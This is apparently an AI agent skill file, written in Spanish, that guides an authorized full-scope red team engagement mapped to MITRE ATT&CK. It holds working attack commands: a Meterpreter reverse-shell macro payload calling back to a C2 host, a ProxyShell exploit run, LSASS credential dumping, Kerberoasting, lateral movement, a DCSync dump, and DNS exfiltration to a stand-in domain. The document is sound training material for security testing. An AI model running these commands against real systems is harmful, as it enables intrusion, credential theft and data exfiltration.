---`r`n---
name: conducting-full-scope-red-team-engagement
description: Planificar y ejecutar una evaluación completa de red, alineada con MITRE ATT&CK, que abarca modelado de amenazas, recolección de información, acceso inicial y post-explotación para evaluar las capacidades de detección, prevención y respuesta de una organización frente a comportamientos de actores avanzados persistentes (APTs). Utilizar cuando se esté escaneando o ejecutando una evaluación completa con objetivos definidos, o en actividades de purple-teaming contra TTPs específicos de un actor adversarial.
domain: cybersecurity
subdomain: red-teaming
tags:
- red-team
- adversary-emulation
- mitre-attack
- penetration-testing
- offensive-security
- purple-team
- ttp-mapping
d3fend_techniques:
- File Metadata Consistency Validation
- Application Protocol Command Analysis
- Identifier Analysis
- Content Format Conversion
- Message Analysis
nist_csf:
- ID.RA-01
- GV.OV-02
- DE.AE-07
mitre_attack:
- T1566.001
- T1059.001
- T1078
- T1071.001
---`r`n# Ejecución de una Evaluación Completa de Red

## Visión General

Una evaluación completa de red simula el comportamiento real del adversario a lo largo de todas las fases de la cadena cibernética — desde la recolección inicial hasta la exfiltración de datos— para evaluar las capacidades de detección, prevención y respuesta de una organización. A diferencia de pruebas de penetración, las operaciones de red priorizan el stealth, la persistencia y escenarios basados en objetivos que imitan amenazas persistentes avanzadas (APTs).

## Cuándo Utilizar

- Cuando se realicen evaluaciones de seguridad que incluyan una evaluación completa de red
- Cuando se sigan procedimientos de respuesta a incidentes relacionados con eventos de seguridad
- Cuando se realicen pruebas o auditorías de seguridad programadas
- Cuando se validen controles de seguridad mediante pruebas prácticas

## Requisitos Previos

- Autorización escrita (documento de Reglas de Operación) firmado por liderazgo ejecutivo
- Alcance definido, incluyendo sistemas dentro y fuera del alcance, contactos de escalada y procedimientos de paro emergente
- Inteligencia de amenazas sobre grupos adversarios relevantes (por ejemplo, APT29, FIN7, Lazarus Group)
- Infraestructura de red: servidores C2, redirecciones, dominios de phishing, entorno de desarrollo de payloads
- Revisión legal que confirme el cumplimiento con la Ley de Fraude y Abuso de Computadoras (CFAA) y leyes locales

## Fases de la Evaluación

### Fase 1: Planificación y Modelado de Amenazas

Mapee la evaluación a tácticas y técnicas específicas de MITRE ATT&CK según el perfil de amenaza:

| Fase de Cadena Cibernética | Táctica de MITRE ATT&CK | Ejemplos de Técnicas |
|---|---|---|
| Reconocimiento | TA0043 | T1593 Búsqueda de Sitios Web/Dominios Abiertos, T1589 Recopilar Información sobre la Identidad de la Víctima |
| Desarrollo de Recursos | TA0042 | T1583.001 Adquirir Infraestructura: Dominios, T1587.001 Desarrollar Capacidades: Malware |
| Acceso Inicial | TA0001 | T1566.001 Phishing con Adjuntos Específicos, T1078 Cuentas Válidas |
| Ejecución | TA0002 | T1059.001 PowerShell, T1204.002 Ejecución por Usuario: Archivo Malicioso |
| Persistencia | TA0003 | T1053.005 Tarea Programada, T1547.001 Claves de Ejecución en Registro |
| Escalación de Privilegios | TA0004 | T1068 Explotación para Escalación de Privilegios, T1548.002 Bypass del UAC |
| Evasión de Defensas | TA0005 | T1055 Inyección de Procesos, T1027 Archivos Obfuscatados |
| Acceso a Credenciales | TA0006 | T1003.001 Memoria LSASS, T1558.003 Kerberoasting |
| Descubrimiento | TA0007 | T1087 Descubrimiento de Cuentas, T1018 Descubrimiento Remoto del Sistema |
| Movimiento Lateral | TA0008 | T1021.002 SMB/Compartimientos Administrativos de Windows, T1550.002 Pass the Hash |
| Recolección | TA0009 | T1560 Archivar Datos Recolectados, T1213 Datos desde Repositorios de Información |
| Exfiltración | TA0010 | T1041 Exfiltración a través del Canal C2, T1048 Exfiltración mediante Protocolo Alternativo |
| Impacto | TA0040 | T1486 Datos Encriptados para Impacto, T1489 Detención de Servicios |

### Fase 2: Reconocimiento (OSINT)

```bash
# Passive DNS enumeration
amass enum -passive -d target.com -o amass_passive.txt

# Certificate transparency log search
python3 -c "
import requests
url = 'https://crt.sh/?q=%.target.com&output=json'
r = requests.get(url)
for cert in r.json():
    print(cert['name_value'])
" | sort -u > subdomains.txt

# LinkedIn employee enumeration
theHarvester -d target.com -b linkedin -l 500 -f harvest_results

# Technology fingerprinting
whatweb -v target.com --log-json=whatweb.json

# Breach data credential search (authorized)
h8mail -t target.com -o h8mail_results.csv
```

### Fase 3: Acceso Inicial

Vectores comunes de acceso inicial en evaluaciones de red:

**Phishing Específico (T1566.001):**
```bash
# Generate payload with macro
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=c2.redteam.local LPORT=443 -f vba -o macro.vba

# Set up GoPhish campaign
# Configure SMTP profile, email template with pretexted lure, and landing page
gophish --config config.json
```

**Explotación de Servicios Externos (T1190):**
```bash
# Scan for vulnerable services
nmap -sV -sC --script vuln -p 80,443,8080,8443 target.com -oA vuln_scan

# Exploit known CVE (example: ProxyShell CVE-2021-34473)
python3 proxyshell_exploit.py -t mail.target.com -e attacker@target.com
```

### Fase 4: Post-Explotación y Movimiento Lateral

```powershell
# Situational awareness (T1082, T1016)
whoami /all
systeminfo
ipconfig /all
net group "Domain Admins" /domain
nltest /dclist:target.com

# Credential harvesting from LSASS (T1003.001)
# Using Havoc C2 built-in module
dotnet inline-execute SafetyKatz.exe sekurlsa::logonpasswords

# Kerberoasting (T1558.003)
Rubeus.exe kerberoast /outfile:kerberoast_hashes.txt

# Lateral movement via WMI (T1047)
wmiexec.py domain/user:password@target-dc -c "whoami"

# Lateral movement via PsExec (T1021.002)
psexec.py domain/admin:password@fileserver.target.com
```

### Fase 5: Logro de Objetivos

Defina y persiga objetivos específicos:

1. **Dominio del Dominio**: Obtener acceso a Domain Admin y credenciales DCSync
2. **Exfiltración de Datos**: Localizar y exfiltrar datos estratégicos (por ejemplo, información personal o registros financieros)
3. **Simulación de Impacto Empresarial**: Demostrar la capacidad de despliegue de ransomware (sin ejecución real)
4. **Acceso Físico**: Clonación de badges, tailgating, acceso a sala de servidores

```bash
# DCSync attack (T1003.006)
secretsdump.py domain/admin:password@dc01.target.com -just-dc-ntlm

# Exfiltration over DNS (T1048.003)
dnscat2 --dns "domain=exfil.redteam.com" --secret=s3cr3t
```

### Fase 6: Informe y Debriefing

El informe debe incluir:

1. **Resumen Ejecutivo**: Impacto empresarial, calificación de riesgo, hallazgos clave
2. **Narrativa del Ataque**: Cronología de actividades con capturas de pantalla y evidencia
3. **Mapeo de MITRE ATT&CK**: Mapa completo de técnicas utilizadas
4. **Hallazgos**: Cada hallazgo con puntuación CVSS, evidencia y recomendaciones de mitigación
5. **Análisis de Brechas en Detección**: Qué detectó el SOC frente a lo que se pasó desapercibido
6. **Recomendaciones para Purple Team**: Reglas específicas de detección para brechas identificadas

## Métricas y KPIs

| Métrica | Descripción |
|---|---|
| Tiempo Promedio para Detectar (MTTD) | Tiempo promedio desde la acción hasta la detección por el SOC |
| Tiempo Promedio para Respuesta (MTTR) | Tiempo promedio desde la detección hasta el contención |
| Cobertura de TTPs | Porcentaje de técnicas ejecutadas que fueron detectadas |
| Tasa de Logro de Objetivos | Porcentaje de objetivos definidos completados |
| Tiempo de Dwell | Tiempo total durante el cual la red mantuvo acceso sin ser detectada |

## Herramientas y Frameworks

- **Frameworks C2**: Havoc, Cobalt Strike, Sliver, Mythic, Brute Ratel C4
- **Reconocimiento**: Amass, Recon-ng, theHarvester, SpiderFoot
- **Explotación**: Metasploit, Impacket, CrackMapExec, Rubeus
- **Post-Explotación**: Mimikatz, SharpCollection, BOF.NET
- **Reportes**: PlexTrac, Ghostwriter, Serpico

## Referencias

- Marco de MITRE ATT&CK: https://attack.mitre.org/
- Guía de Red Team: https://redteam.guide/
- PTES (Ejecución Estándar de Pruebas de Penetración): http://www.pentest-standard.org/
- Marco TIBER-EU para Red Teaming: https://www.ecb.europa.eu/paym/cyber-resilience/tiber-eu/
- CBEST Testing Orientado a Inteligencia: https://www.bankofengland.co.uk/financial-stability/financial-sector-continuity